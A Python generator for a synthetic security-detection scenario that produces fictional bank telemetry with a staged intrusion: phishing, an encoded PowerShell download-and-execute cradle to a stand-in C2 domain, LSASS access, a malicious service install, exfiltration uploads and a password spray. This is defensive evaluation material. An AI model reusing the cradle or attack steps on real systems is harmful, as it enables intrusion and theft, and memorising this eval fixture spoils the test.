#!/usr/bin/env python3
"""Gera o cenário `intrusao-bancaria-01` (ADR 0021 §2): três dias de telemetria de um banco fictício com uma
intrusão ramificada no meio de ruído benigno.

    python3 evals/cenarios/intrusao-bancaria-01/gerar.py [--semente 2611] [--destino DIR]

Saída em `dados/` (versionada): winlogbeat.jsonl (Sysmon + Security), proxy.jsonl (W3C, hora local -03:00 sem
fuso), zeek-dns.jsonl, entra-signin.jsonl, secops-udm.jsonl (gateway de e-mail), datadog-logs.jsonl (API de
pagamentos), ambiente/{cmdb.json, inventario.yaml, mudancas.json} e MANIFESTO.json com o sha256 de cada arquivo.
Mesma semente, mesmos bytes (o teste `test_avaliar_gerador` confere). O que é ataque e o que é ruído está só no
gabarito (`evals/gabaritos/intrusao-bancaria-01.yaml`), nunca nos registros.
"""
import argparse
import hashlib
import json
import random
import sys
from datetime import timedelta
from pathlib import Path

AQUI = Path(__file__).resolve().parent
sys.path.insert(0, str(AQUI.parent))
import sintetico as S  # noqa: E402

INICIO = S.t0("2026-11-23T00:00:00Z")
DIAS = 3
BRT = timedelta(hours=-3)

EGRESS = "203.0.113.10"           # NAT corporativo (Entra vê este IP)
C2_IP, C2_DOM = "198.51.100.77", "cdn-atualizacoes.example"
EXFIL_IP, EXFIL_DOM = "198.51.100.140", "arquivos-temp.example"
SPRAY_IP = "203.0.113.45"
PHISH_FROM, PHISH_DOC = "financeiro@nf-cobranca.example", "boleto_vencido_2411.docm"
BACKUP_DOM = f"backup-nuvem.{S.DOMINIO}"
AV_DOM = "telemetria.antivirus-corp.example"

NOMES = ["ana.martins", "bruno.alves", "carla.mendes", "diego.rocha", "elisa.prado", "fabio.nunes", "gabriela.lima",
         "henrique.costa", "isabela.reis", "joao.pereira", "karina.duarte", "leandro.souza", "mariana.lopes",
         "nelson.barros", "olivia.campos", "paulo.ribeiro", "quezia.moura", "rafael.teixeira", "sabrina.freitas"]
EXTRA_ENTRA = ["tiago.monteiro", "ursula.vieira", "vitor.cardoso", "wesley.pinto", "ximena.araujo", "yuri.batista",
               "zelia.correia", "adriano.melo", "beatriz.farias", "caio.ramos", "denise.lacerda", "eduardo.sales",
               "fernanda.queiroz", "gustavo.peixoto", "helena.antunes", "igor.matos", "juliana.brito",
               "kleber.fonseca", "luana.siqueira", "marcos.dantas", "natalia.guerra"]
VITIMA, VITIMA_HOST, VITIMA_IP = "mariana.lopes", "ws-fin-07", "192.0.2.57"
SVC = "svc-pagamentos"
SITES = [("portal.%s" % S.DOMINIO, "192.0.2.200"), ("intranet.%s" % S.DOMINIO, "192.0.2.201"),
         ("outlook.office365.example", "203.0.113.20"), ("teams.microsoft.example", "203.0.113.21"),
         ("noticias-economia.example", "203.0.113.60"), ("bcb-normativos.example", "203.0.113.61"),
         ("cdn.fonts.example", "203.0.113.62"), ("b3-cotacoes.example", "203.0.113.63")]
APPS_ENTRA = ["Office 365 Exchange Online", "Microsoft Teams", "Office 365 SharePoint Online", "Portal RH"]

WIN = "C:\\Windows\\System32\\"
IMG = {"explorer": "C:\\Windows\\explorer.exe", "userinit": WIN + "userinit.exe",
       "chrome": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
       "outlook": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
       "winword": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
       "excel": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
       "teams": "C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe",
       "powershell": WIN + "WindowsPowerShell\\v1.0\\powershell.exe", "cmd": WIN + "cmd.exe",
       "svchost": WIN + "svchost.exe", "services": WIN + "services.exe", "msmpeng":
       "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090\\MsMpEng.exe",
       "psexec": "C:\\Tools\\Sysinternals\\PsExec64.exe", "psexesvc": "C:\\Windows\\PSEXESVC.exe",
       "gpupdate": WIN + "gpupdate.exe", "lsass": WIN + "lsass.exe", "mmc": WIN + "mmc.exe",
       "robocopy": WIN + "Robocopy.exe"}


def hosts():
    ws = {}
    for i, u in enumerate(NOMES):
        h = VITIMA_HOST if u == VITIMA else f"ws-{'fin' if i % 3 == 0 else 'ag'}-{i + 10:02d}"
        ip = VITIMA_IP if u == VITIMA else f"192.0.2.{100 + i}"
        ws[u] = (h, ip)
    return ws


def gerar(semente):
    rng = random.Random(semente)
    out = S.Saida()
    w = S.Windows(out, rng)
    ws = hosts()
    lsass_guid = {}

    def proxy(ts, ip, usuario, metodo, host, uri, status, enviados, recebidos, ua="Mozilla/5.0 (Windows NT 10.0)"):
        local = ts + BRT
        out.add("proxy.jsonl", ts, {"time": local.strftime("%Y-%m-%d %H:%M:%S"), "c-ip": ip, "cs-username": usuario,
                                    "cs-method": metodo, "cs-host": host, "cs-uri": uri, "sc-status": status,
                                    "cs-bytes": enviados, "sc-bytes": recebidos, "cs(User-Agent)": ua,
                                    "s-action": "TCP_TUNNEL" if metodo == "CONNECT" else "TCP_MISS"})

    def dns(ts, ip, nome, resp, rcode="NOERROR"):
        out.add("zeek-dns.jsonl", ts, {"ts": round(ts.timestamp() + rng.random() / 1000, 6), "uid": S.zeek_uid(rng),
                                       "id.orig_h": ip, "id.orig_p": rng.randrange(49152, 65535),
                                       "id.resp_h": "192.0.2.53", "id.resp_p": 53, "proto": "udp",
                                       "query": nome, "qtype_name": "A", "rcode_name": rcode,
                                       "answers": [resp] if resp else [], "TTLs": [300.0] if resp else []})

    def entra(ts, upn, app, ip, codigo, motivo="Other", pais="BR", ua="Mozilla/5.0 (Windows NT 10.0) Edge/130",
              disp=None):
        out.add("entra-signin.jsonl", ts, {
            "id": "%032x" % rng.getrandbits(128), "createdDateTime": S.iso(ts, ms=False),
            "userPrincipalName": f"{upn}@{S.DOMINIO}", "userDisplayName": upn.replace(".", " ").title(),
            "appDisplayName": app, "ipAddress": ip, "clientAppUsed": "Browser", "userAgent": ua,
            "correlationId": "%032x" % rng.getrandbits(128), "isInteractive": True,
            "status": {"errorCode": codigo, "failureReason": motivo},
            "location": {"city": "Sao Paulo" if pais == "BR" else "Amsterdam", "countryOrRegion": pais},
            "deviceDetail": {"displayName": disp or "", "operatingSystem": "Windows10" if disp else ""},
            "conditionalAccessStatus": "success" if codigo == 0 else "notApplied"})

    def email(ts, de, para, assunto, anexo=None, acao="ALLOW"):
        reg = {"metadata": {"event_type": "EMAIL_TRANSACTION", "event_timestamp": S.iso(ts), "product_name":
                            "Gateway de E-mail", "vendor_name": "Exemplo", "log_type": "EMAIL_GATEWAY"},
               "observer": {"hostname": "mx-gw-01"}, "network": {"email": {"from": de, "to": [para],
                                                                          "subject": [assunto]}},
               "target": {"user": {"userid": para.split("@")[0], "email_addresses": [para]}},
               "security_result": [{"action": acao}]}
        if anexo:
            reg["target"]["file"] = {"full_path": anexo, "sha256": hashlib.sha256(anexo.encode()).hexdigest()}
        out.add("secops-udm.jsonl", ts, reg)

    def dd(ts, host, servico, mensagem, attrs):
        out.add("datadog-logs.jsonl", ts, {"timestamp": S.iso(ts), "host": host, "service": servico, "status": "info",
                                           "message": mensagem, "attributes": attrs,
                                           "tags": [f"env:prod", f"service:{servico}"]})

    # ---------------------------------------------------------------- ruído: estações (Sysmon + Security)
    sessao_vitima = {}
    for d in range(DIAS):
        dia = INICIO + timedelta(days=d)
        for u, (h, ip) in sorted(ws.items()):
            ent = dia + timedelta(hours=11, minutes=rng.randrange(-25, 30), seconds=rng.randrange(60))
            lid = S.logon_id(rng)
            if u == VITIMA:
                sessao_vitima[d] = lid
            w.logon(ent, h, u, 2, lid, lguid=S.guid(rng), estacao=h.upper())
            dns(ent + timedelta(seconds=2), ip, f"dc-01.{S.FQDN}", "192.0.2.5")
            ug = S.guid(rng)
            w.proc(ent + timedelta(seconds=3), h, f"{S.AD}\\{u}", IMG["userinit"], "userinit.exe", ug,
                   rng.randrange(1000, 9000), "{00000000-0000-0000-0000-000000000000}", "", lid)
            eg = S.guid(rng)
            epid = rng.randrange(1000, 9000)
            w.proc(ent + timedelta(seconds=5), h, f"{S.AD}\\{u}", IMG["explorer"], "C:\\Windows\\Explorer.EXE", eg,
                   epid, ug, IMG["userinit"], lid)
            if u == VITIMA:
                sessao_vitima[(d, "explorer")] = (eg, ent + timedelta(seconds=5))
            for k, app in enumerate(["chrome", "outlook", "teams"]):
                tp = ent + timedelta(minutes=1 + k, seconds=rng.randrange(60))
                ag, apid = S.guid(rng), rng.randrange(1000, 9000)
                img = IMG[app].replace("{u}", u)
                w.proc(tp, h, f"{S.AD}\\{u}", img, f'"{img}"', ag, apid, eg, IMG["explorer"], lid)
                for _ in range(rng.randrange(1, 3)):
                    site, sip = rng.choice(SITES)
                    tc = tp + timedelta(minutes=rng.randrange(1, 300))
                    w.dns(tc - timedelta(seconds=1), h, f"{S.AD}\\{u}", img, ag, apid, site, sip)
                    w.conexao(tc, h, f"{S.AD}\\{u}", img, ag, apid, ip, sip, 443)
            # navegação no proxy
            for _ in range(rng.randrange(4, 8)):
                site, sip = rng.choice(SITES)
                tn = ent + timedelta(minutes=rng.randrange(5, 560))
                dns(tn - timedelta(seconds=1), ip, site, sip)
                proxy(tn, ip, u, rng.choice(["GET", "GET", "GET", "POST"]), site, f"https://{site}/",
                      200, rng.randrange(400, 4000), rng.randrange(2000, 400000))
            # antivírus: periódico e benigno (a cada 2 h, o dia todo, com a consulta DNS)
            for k in range(12):
                ta = dia + timedelta(hours=2 * k, minutes=int(hashlib.sha256(h.encode()).hexdigest(), 16) % 7, seconds=rng.randrange(5))
                dns(ta - timedelta(seconds=1), ip, AV_DOM, "203.0.113.90")
                proxy(ta, ip, "-", "GET", AV_DOM, f"https://{AV_DOM}/v2/assinaturas", 200, 650,
                      rng.randrange(40000, 90000), ua="AVCorp-Updater/7.1")
            # Defender (SYSTEM) e desbloqueio
            sg = S.guid(rng)
            w.proc(dia + timedelta(hours=rng.randrange(1, 23), minutes=rng.randrange(60)), h,
                   "NT AUTHORITY\\SYSTEM", IMG["msmpeng"], '"MsMpEng.exe" -update', sg, rng.randrange(1000, 9000),
                   S.guid(rng), IMG["services"], "0x3e7")
            un = ent + timedelta(hours=4, minutes=rng.randrange(60))
            lid7 = S.logon_id(rng)
            w.logon(un, h, u, 7, lid7, lguid=S.guid(rng), estacao=h.upper())
            w.logoff(ent + timedelta(hours=9, minutes=rng.randrange(40)), h, u, lid, 2)
            # DC: TGT e TGS
            w.sec(ent - timedelta(seconds=1), "dc-01", 4768, TargetUserName=u, TargetDomainName=S.AD,
                  IpAddress=f"::ffff:{ip}", Status="0x0", ServiceName="krbtgt", TicketEncryptionType="0x12")
            w.sec(ent + timedelta(minutes=rng.randrange(20, 60)), "dc-01", 4769, TargetUserName=f"{u}@{S.AD}",
                  ServiceName="srv-arq-02$", IpAddress=f"::ffff:{ip}", Status="0x0", LogonGuid=S.guid(rng),
                  TicketEncryptionType="0x12")
            # e-mail benigno
            for _ in range(rng.randrange(2, 5)):
                te = ent + timedelta(minutes=rng.randrange(0, 500))
                de = rng.choice([f"comunicacao@{S.DOMINIO}", f"rh@{S.DOMINIO}", "noticias@bcb-normativos.example",
                                 f"{rng.choice(NOMES)}@{S.DOMINIO}", "faturamento@fornecedor-ti.example"])
                anexo = rng.choice([None, None, "relatorio_semanal.pdf", "planilha_metas.xlsx"])
                email(te, de, f"{u}@{S.DOMINIO}", rng.choice(["Reunião de alinhamento", "Comunicado interno",
                                                                "Relatório semanal", "Atualização normativa"]), anexo)
            # Entra: sign-in corporativo
            for _ in range(rng.randrange(1, 3)):
                entra(ent + timedelta(minutes=rng.randrange(0, 400)), u, rng.choice(APPS_ENTRA), EGRESS, 0,
                      motivo="Other", disp=h.upper())
        for u in EXTRA_ENTRA:  # contas sem estação no recorte (agências e home office)
            for _ in range(rng.randrange(1, 3)):
                te = dia + timedelta(hours=11, minutes=rng.randrange(0, 560))
                entra(te, u, rng.choice(APPS_ENTRA), rng.choice([EGRESS, EGRESS, "198.51.100.210"]), 0)
            if rng.random() < 0.25:  # erro de senha comum, uma vez
                entra(dia + timedelta(hours=12, minutes=rng.randrange(300)), u, "Office 365 Exchange Online",
                      EGRESS, 50126, "Error validating credentials due to invalid username or password.")

    # ---------------------------------------------------------------- ruído: servidores
    for hora in range(DIAS * 24):
        th = INICIO + timedelta(hours=hora, minutes=7, seconds=rng.randrange(30))
        lid = S.logon_id(rng)
        # monitoração NTLM do mon-01 na srv-pag-01 (só Security: o servidor não tem Sysmon)
        w.logon(th, "srv-pag-01", "svc-monitor", 3, lid, ip="192.0.2.40", pacote="NTLM", estacao="MON-01")
        w.logoff(th + timedelta(seconds=4), "srv-pag-01", "svc-monitor", lid, 3)
        # Datadog: heartbeat do agente e tráfego da API de pagamentos
        dd(th, "srv-pag-01", "datadog-agent", "agent heartbeat", {"evt": {"name": "heartbeat", "outcome": "success"}})
        if 10 <= th.hour <= 23:
            for _ in range(rng.randrange(3, 7)):
                tr = th + timedelta(minutes=rng.randrange(60), seconds=rng.randrange(60))
                rota, metodo, st = rng.choice([("/v1/pix", "POST", 201), ("/v1/boletos", "POST", 201),
                                               ("/v1/saldo", "GET", 200), ("/v1/extrato", "GET", 200),
                                               ("/v1/pix", "POST", 422)])
                dd(tr, "srv-pag-01", "api-pagamentos", f"{metodo} {rota} {st}",
                   {"http": {"method": metodo, "status_code": st, "url": f"https://api-pagamentos.{S.DOMINIO}{rota}",
                             "url_details": {"host": f"api-pagamentos.{S.DOMINIO}"}},
                    "network": {"client": {"ip": "192.0.2.41"}}, "usr": {"id": "svc-ib-web"},
                    "duration": rng.randrange(20, 400) * 1_000_000})
        # srv-arq-02 (Sysmon + Security): tarefa de indexação de hora em hora
        if hora % 3 == 0:
            w.proc(th + timedelta(minutes=1), "srv-arq-02", "NT AUTHORITY\\SYSTEM", IMG["svchost"],
                   "svchost.exe -k netsvcs -p -s Schedule", S.guid(rng), rng.randrange(500, 3000), S.guid(rng),
                   IMG["services"], "0x3e7")
    for d in range(DIAS):
        dia = INICIO + timedelta(days=d)
        # acesso a compartilhamento (Kerberos) na srv-arq-02
        for u, (h, ip) in sorted(ws.items()):
            if rng.random() < 0.6:
                ta = dia + timedelta(hours=12, minutes=rng.randrange(0, 400))
                lid = S.logon_id(rng)
                w.logon(ta, "srv-arq-02", u, 3, lid, ip=ip, lguid=S.guid(rng), estacao=h.upper())
                w.logoff(ta + timedelta(minutes=rng.randrange(1, 30)), "srv-arq-02", u, lid, 3)
        # backup noturno: volume alto, destino próprio (benigno)
        for k in range(6):
            tb = dia + timedelta(hours=4, minutes=5 * k, seconds=rng.randrange(20))
            proxy(tb, "192.0.2.30", "svc-backup", "PUT", BACKUP_DOM,
                  f"https://{BACKUP_DOM}/vault/srv-arq-02/{dia:%Y%m%d}/parte-{k:02d}.bkp", 201,
                  rng.randrange(320_000_000, 380_000_000), 512, ua="VeeamAgent/12.1")
        dns(dia + timedelta(hours=4, seconds=-2), "192.0.2.30", BACKUP_DOM, "192.0.2.230")
        # administrador no jump server
        tj = dia + timedelta(hours=12, minutes=rng.randrange(0, 30))
        lj = S.logon_id(rng)
        w.logon(tj, "adm-jump-01", "op.ricardo", 10, lj, ip="192.0.2.115", lguid=S.guid(rng), estacao="WS-AG-15")
        mg = S.guid(rng)
        w.proc(tj + timedelta(minutes=2), "adm-jump-01", f"{S.AD}\\op.ricardo", IMG["mmc"],
               '"mmc.exe" "C:\\Windows\\system32\\dsa.msc"', mg, rng.randrange(1000, 9000), S.guid(rng),
               IMG["explorer"], lj)
        if d == 1:
            sessao_vitima["jump"] = (tj, lj)
        w.logoff(tj + timedelta(hours=6), "adm-jump-01", "op.ricardo", lj, 10)

    # ---------------------------------------------------------------- falso positivo: PsExec legítimo (CHG-20431)
    tj, lj = sessao_vitima["jump"]
    tp = INICIO + timedelta(days=1, hours=18, minutes=10, seconds=12)
    pg, ppid = S.guid(rng), 7311
    w.proc(tp, "adm-jump-01", f"{S.AD}\\op.ricardo", IMG["psexec"],
           'PsExec64.exe -accepteula \\\\srv-arq-02 -u BEX\\adm.ricardo cmd /c "gpupdate /force"', pg, ppid,
           S.guid(rng), IMG["cmd"], lj)
    g2 = S.guid(rng)
    w.sec(tp + timedelta(seconds=1), "adm-jump-01", 4648, SubjectUserName="op.ricardo", SubjectDomainName=S.AD,
          SubjectLogonId=lj, TargetUserName="adm.ricardo", TargetDomainName=S.AD,
          TargetServerName=f"srv-arq-02.{S.FQDN}", LogonGuid=g2, ProcessId=hex(ppid), ProcessName=IMG["psexec"],
          IpAddress="-")
    l2 = S.logon_id(rng)
    w.logon(tp + timedelta(seconds=2), "srv-arq-02", "adm.ricardo", 3, l2, ip="192.0.2.10", lguid=g2,
            estacao="ADM-JUMP-01")
    w.sec(tp + timedelta(seconds=3), "srv-arq-02", 4697, SubjectUserName="adm.ricardo", SubjectDomainName=S.AD,
          SubjectLogonId=l2, ServiceName="PSEXESVC", ServiceFileName="%SystemRoot%\\PSEXESVC.exe",
          ServiceType="0x10", ServiceStartType="3", ServiceAccount="LocalSystem")
    sg = S.guid(rng)
    w.proc(tp + timedelta(seconds=4), "srv-arq-02", "NT AUTHORITY\\SYSTEM", IMG["psexesvc"], "C:\\Windows\\PSEXESVC.exe",
           sg, 4120, S.guid(rng), IMG["services"], "0x3e7")
    cg = S.guid(rng)
    w.proc(tp + timedelta(seconds=5), "srv-arq-02", f"{S.AD}\\adm.ricardo", IMG["cmd"], 'cmd /c "gpupdate /force"', cg,
           4188, sg, IMG["psexesvc"], l2)
    w.proc(tp + timedelta(seconds=6), "srv-arq-02", f"{S.AD}\\adm.ricardo", IMG["gpupdate"], "gpupdate /force",
           S.guid(rng), 4201, cg, IMG["cmd"], l2)
    w.logoff(tp + timedelta(seconds=40), "srv-arq-02", "adm.ricardo", l2, 3)

    # ---------------------------------------------------------------- ataque
    d1 = INICIO + timedelta(days=1)
    lid_v = sessao_vitima[1]
    exp_guid, _ = sessao_vitima[(1, "explorer")]
    t_mail = d1 + timedelta(hours=15, minutes=41, seconds=10)
    email(t_mail, PHISH_FROM, f"{VITIMA}@{S.DOMINIO}", "Boleto vencido - NF 2411", PHISH_DOC)
    email(t_mail + timedelta(seconds=40), PHISH_FROM, f"joao.pereira@{S.DOMINIO}", "Boleto vencido - NF 2411",
          PHISH_DOC, acao="QUARANTINE")
    t_doc = t_mail + timedelta(minutes=2, seconds=10)
    wg, wpid = S.guid(rng), 5884
    w.proc(t_doc, VITIMA_HOST, f"{S.AD}\\{VITIMA}", IMG["winword"],
           f'"{IMG["winword"]}" /n "C:\\Users\\{VITIMA}\\Downloads\\{PHISH_DOC}" /o ""', wg, wpid, exp_guid,
           IMG["explorer"], lid_v)
    t_ps = t_doc + timedelta(seconds=21)
    psg, pspid = S.guid(rng), 6700
    carga = S.ps_enc(f"$c=New-Object Net.WebClient;IEX $c.DownloadString('https://{C2_DOM}/a.ps1')")
    w.proc(t_ps, VITIMA_HOST, f"{S.AD}\\{VITIMA}", IMG["powershell"],
           f"powershell.exe -NoP -W Hidden -enc {carga}", psg, pspid, wg, IMG["winword"], lid_v,
           pai_linha=f'"{IMG["winword"]}" /n "C:\\Users\\{VITIMA}\\Downloads\\{PHISH_DOC}"')
    w.dns(t_ps + timedelta(seconds=2), VITIMA_HOST, f"{S.AD}\\{VITIMA}", IMG["powershell"], psg, pspid, C2_DOM, C2_IP)
    # beaconing: 300 s ± 20 s até o fim do dia 3 (C2 por HTTPS)
    tb = t_ps + timedelta(seconds=4)
    n = 0
    fim_c2 = INICIO + timedelta(days=3, minutes=-6)
    while tb < fim_c2:
        if n % 12 == 0:
            dns(tb - timedelta(seconds=1), VITIMA_IP, C2_DOM, C2_IP)
        w.conexao(tb, VITIMA_HOST, f"{S.AD}\\{VITIMA}", IMG["powershell"], psg, pspid, VITIMA_IP, C2_IP, 443)
        proxy(tb + timedelta(seconds=1), VITIMA_IP, VITIMA, "CONNECT", C2_DOM, f"{C2_DOM}:443", 200,
              rng.randrange(900, 1400), rng.randrange(300, 2200), ua="Mozilla/5.0 (Windows NT; Windows NT 10.0; pt-BR) "
                                                                    "WindowsPowerShell/5.1")
        tb += timedelta(seconds=300 + rng.randrange(-20, 21))
        n += 1
    # acesso à memória do LSASS
    t_ls = t_ps + timedelta(minutes=21, seconds=31)
    w.sysmon(t_ls, VITIMA_HOST, 10, SourceProcessGuid=psg, SourceProcessId=str(pspid), SourceImage=IMG["powershell"],
             SourceUser=f"{S.AD}\\{VITIMA}", TargetProcessGuid="{4c3a1f00-77aa-4e10-9d1e-00000000a5a5}",
             TargetProcessId="712", TargetImage=IMG["lsass"], GrantedAccess="0x1010",
             CallTrace="C:\\Windows\\SYSTEM32\\ntdll.dll+9d204|UNKNOWN(00000216A1B2C3D4)")
    # credencial explícita da conta de serviço -> logon de rede na srv-pag-01 (LogonGuid)
    t_cr = t_ls + timedelta(minutes=14, seconds=50)
    g1 = S.guid(rng)
    w.sec(t_cr, VITIMA_HOST, 4648, SubjectUserName=VITIMA, SubjectDomainName=S.AD, SubjectLogonId=lid_v,
          TargetUserName=SVC, TargetDomainName=S.AD, TargetServerName=f"srv-pag-01.{S.FQDN}", LogonGuid=g1,
          ProcessId=hex(pspid), ProcessName=IMG["powershell"], IpAddress="-")
    w.sec(t_cr + timedelta(seconds=1), "dc-01", 4769, TargetUserName=f"{SVC}@{S.AD}", ServiceName="srv-pag-01$",
          IpAddress=f"::ffff:{VITIMA_IP}", Status="0x0", LogonGuid=g1, TicketEncryptionType="0x17")
    l3 = "0x9f12e4"
    w.logon(t_cr + timedelta(seconds=2), "srv-pag-01", SVC, 3, l3, ip=VITIMA_IP, lguid=g1, estacao=VITIMA_HOST.upper())
    w.sec(t_cr + timedelta(seconds=7), "srv-pag-01", 4697, SubjectUserName=SVC, SubjectDomainName=S.AD,
          SubjectLogonId=l3, ServiceName="PagSyncSvc", ServiceFileName="C:\\Windows\\Temp\\pgsync.exe",
          ServiceType="0x10", ServiceStartType="3", ServiceAccount="LocalSystem")
    # staging na srv-pag-01: sem telemetria de endpoint (lacuna esperada). Exfiltração vista só no proxy.
    t_ex = INICIO + timedelta(days=2, hours=5, minutes=14, seconds=30)
    dns(t_ex - timedelta(seconds=3), "192.0.2.20", EXFIL_DOM, EXFIL_IP)
    for k, b in enumerate((61_854_211, 63_120_778, 58_402_936)):
        proxy(t_ex + timedelta(minutes=7 * k), "192.0.2.20", "-", "POST", EXFIL_DOM,
              f"https://{EXFIL_DOM}/api/upload?part={k + 1}", 200, b, 311, ua="curl/8.4.0")
    # password spray no Entra, em paralelo, de IP externo (uma senha certa, MFA negado)
    t_sp = d1 + timedelta(hours=16, minutes=2)
    alvos = sorted(NOMES + EXTRA_ENTRA)
    rng.shuffle(alvos)
    for k, u in enumerate(alvos[:34]):
        ts = t_sp + timedelta(seconds=55 * k + rng.randrange(10))
        if u == "rafael.teixeira":
            entra(ts, u, "Office 365 Exchange Online", SPRAY_IP, 500121,
                  "Authentication failed during strong authentication request.", pais="NL", ua="python-requests/2.31")
        else:
            entra(ts, u, "Office 365 Exchange Online", SPRAY_IP, 50126,
                  "Error validating credentials due to invalid username or password.", pais="NL",
                  ua="python-requests/2.31")
    if "rafael.teixeira" not in alvos[:34]:
        entra(t_sp + timedelta(minutes=33), "rafael.teixeira", "Office 365 Exchange Online", SPRAY_IP, 500121,
              "Authentication failed during strong authentication request.", pais="NL", ua="python-requests/2.31")
    return out


def ambiente(destino):
    ws = hosts()
    cmdb = {"organizacao": "Banco Exemplo S.A. (fictício)", "dominio": S.DOMINIO, "ad": S.AD,
            "hosts": [{"host": h, "ip": ip, "funcao": "estacao", "dono": u, "telemetria_esperada": ["sysmon", "winsec"]}
                      for u, (h, ip) in sorted(ws.items())] + [
                {"host": "dc-01", "ip": "192.0.2.5", "funcao": "controlador de dominio", "telemetria_esperada": ["winsec"]},
                {"host": "srv-pag-01", "ip": "192.0.2.20", "funcao": "servidor de pagamentos (critico)",
                 "telemetria_esperada": ["sysmon", "winsec", "datadog"]},
                {"host": "srv-bkp-01", "ip": "192.0.2.30", "funcao": "servidor de backup", "telemetria_esperada": ["proxy"]},
                {"host": "srv-arq-02", "ip": "192.0.2.12", "funcao": "servidor de arquivos",
                 "telemetria_esperada": ["sysmon", "winsec"]},
                {"host": "adm-jump-01", "ip": "192.0.2.10", "funcao": "jump server de administracao",
                 "telemetria_esperada": ["sysmon", "winsec"]},
                {"host": "mon-01", "ip": "192.0.2.40", "funcao": "monitoracao", "telemetria_esperada": []},
                {"host": "ib-web-01", "ip": "192.0.2.41", "funcao": "front do internet banking", "telemetria_esperada": []}],
            "destinos_proprios": [BACKUP_DOM, f"portal.{S.DOMINIO}", f"intranet.{S.DOMINIO}"],
            "egress_nat": EGRESS,
            "contas_servico": {SVC: {"admin_em": ["srv-pag-01"], "uso": "API de pagamentos"},
                               "svc-backup": {"admin_em": ["srv-arq-02", "srv-bkp-01"], "uso": "backup"},
                               "svc-monitor": {"admin_em": [], "uso": "monitoracao"}},
            "admins": {"adm.ricardo": {"admin_em": ["srv-arq-02", "srv-pag-01", "adm-jump-01"]}}}
    estacoes = sorted(h for h, _ in ws.values())
    servidores = ["adm-jump-01", "dc-01", "srv-arq-02", "srv-pag-01"]
    contas = sorted(set(NOMES + EXTRA_ENTRA))
    inv = ("# Inventário fictício (CMDB do Banco Exemplo, recorte do cenário)\n"
           f"estacoes: [{', '.join(estacoes)}]\n"
           f"windows: [{', '.join(sorted(estacoes + servidores))}]\n"
           f"contas_entra: [{', '.join(contas)}]\n")
    mudancas = {"mudancas": [{"id": "CHG-20431", "titulo": "Reaplicar GPO de compartilhamentos na srv-arq-02",
                              "executor": "adm.ricardo", "origem": "adm-jump-01", "alvo": "srv-arq-02",
                              "ferramenta": "PsExec", "janela": {"de": "2026-11-24T18:00:00Z",
                                                                  "ate": "2026-11-24T19:00:00Z"},
                              "aprovada_por": "gerencia-infra", "estado": "executada"}]}
    destino = Path(destino) / "ambiente"
    destino.mkdir(parents=True, exist_ok=True)
    arquivos = {"cmdb.json": json.dumps(cmdb, indent=1, sort_keys=True, ensure_ascii=False) + "\n",
                "inventario.yaml": inv,
                "mudancas.json": json.dumps(mudancas, indent=1, sort_keys=True, ensure_ascii=False) + "\n"}
    man = {}
    for nome, texto in arquivos.items():
        (destino / nome).write_text(texto, encoding="utf-8")
        man[f"ambiente/{nome}"] = {"sha256": hashlib.sha256(texto.encode()).hexdigest()}
    return man


def main(argv=None):
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--semente", type=int, default=2611)
    p.add_argument("--destino", default=str(AQUI / "dados"))
    a = p.parse_args(argv)
    man = gerar(a.semente).escrever(a.destino)
    man.update(ambiente(a.destino))
    total = sum(v.get("registros", 0) for v in man.values())
    (Path(a.destino) / "MANIFESTO.json").write_text(json.dumps(
        {"cenario": "intrusao-bancaria-01", "semente": a.semente, "eventos": total, "arquivos": man},
        indent=1, sort_keys=True) + "\n", encoding="utf-8")
    print(f"{total} eventos em {len([k for k in man if 'registros' in man[k]])} arquivos -> {a.destino}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
